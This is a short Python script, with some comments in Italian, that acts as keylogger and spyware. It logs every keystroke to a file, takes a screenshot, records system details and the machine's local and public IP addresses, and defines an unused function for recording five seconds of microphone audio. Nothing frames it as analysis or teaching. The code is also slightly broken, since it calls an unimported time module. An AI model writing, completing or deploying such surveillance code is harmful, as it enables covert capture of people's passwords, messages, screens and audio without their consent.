from pynput import keyboard # libreria  controllo input dispositivi
import socket     # libreria share di informazioni 
import requests
import pyautogui
import platform
import pyaudio
import wave

CHUNK = 1024
FORMAT = pyaudio.paInt16
CHANNEL = 1
RATE = 44100
RECORD_SECONDS = 5
WAVE_OUTPUT_FILENAME = "output.wav"

audio = pyaudio.PyAudio()

def microphone():
    audio = pyaudio.PyAudio()
    stream = audio.open(format=FORMAT, channels=CHANNEL,
                        input=True, rate=RATE,
                        frames_per_buffer=CHUNK)
    frames = []
    for _ in range(int(RATE / CHUNK * RECORD_SECONDS)):
        frames.append(stream.read(CHUNK))
    stream.stop_stream()
    stream.close()

    wf = wave.open(WAVE_OUTPUT_FILENAME, mode="wb")
    wf.setnchannels(CHANNEL)
    wf.setsampwidth(audio.get_sample_size(FORMAT))  # PRIMA di terminate
    wf.setframerate(RATE)                           # set, non get
    wf.writeframes(b"".join(frames))
    wf.close()
    audio.terminate()                               # ULTIMO

def get_ip():
    try:
        local_ip = socket.gethostbyname(socket.gethostname())
    except OSError:
        local_ip = "unknown"
    try:
        public_ip = requests.get("https://api.ipify.org/", timeout=5).text
    except requests.RequestException:
        public_ip = "unknown"
    with open("ip.txt", "w") as f:
        f.write(f"local: {local_ip}\npublic: {public_ip}\n")


def screenshot():
  pyautogui.screenshot('screenshot.png')

def system_info():
  with open('system', 'w') as file_:
    file_.write(f'''
{platform.processor()}\n{platform.architecture()}\n{platform.system()}\n{platform.release()} ''')

def handle_keys(key):
    if key == keyboard.Key.esc:
        return False
    try:
        k = key.char
    except AttributeError:
        k = str(key)
    if k is None:
        return
    with open("keys.txt", "a") as f:
        f.write(k + "\n")

if __name__ == "__main__":
    system_info()
    get_ip()
    screenshot()

    listener = keyboard.Listener(on_press=handle_keys, daemon=True)
    listener.start()

    try:
        while listener.running:
            time.sleep(0.2)
    except KeyboardInterrupt:
        pass
    finally:
        listener.stop()
        listener.join(timeout=1)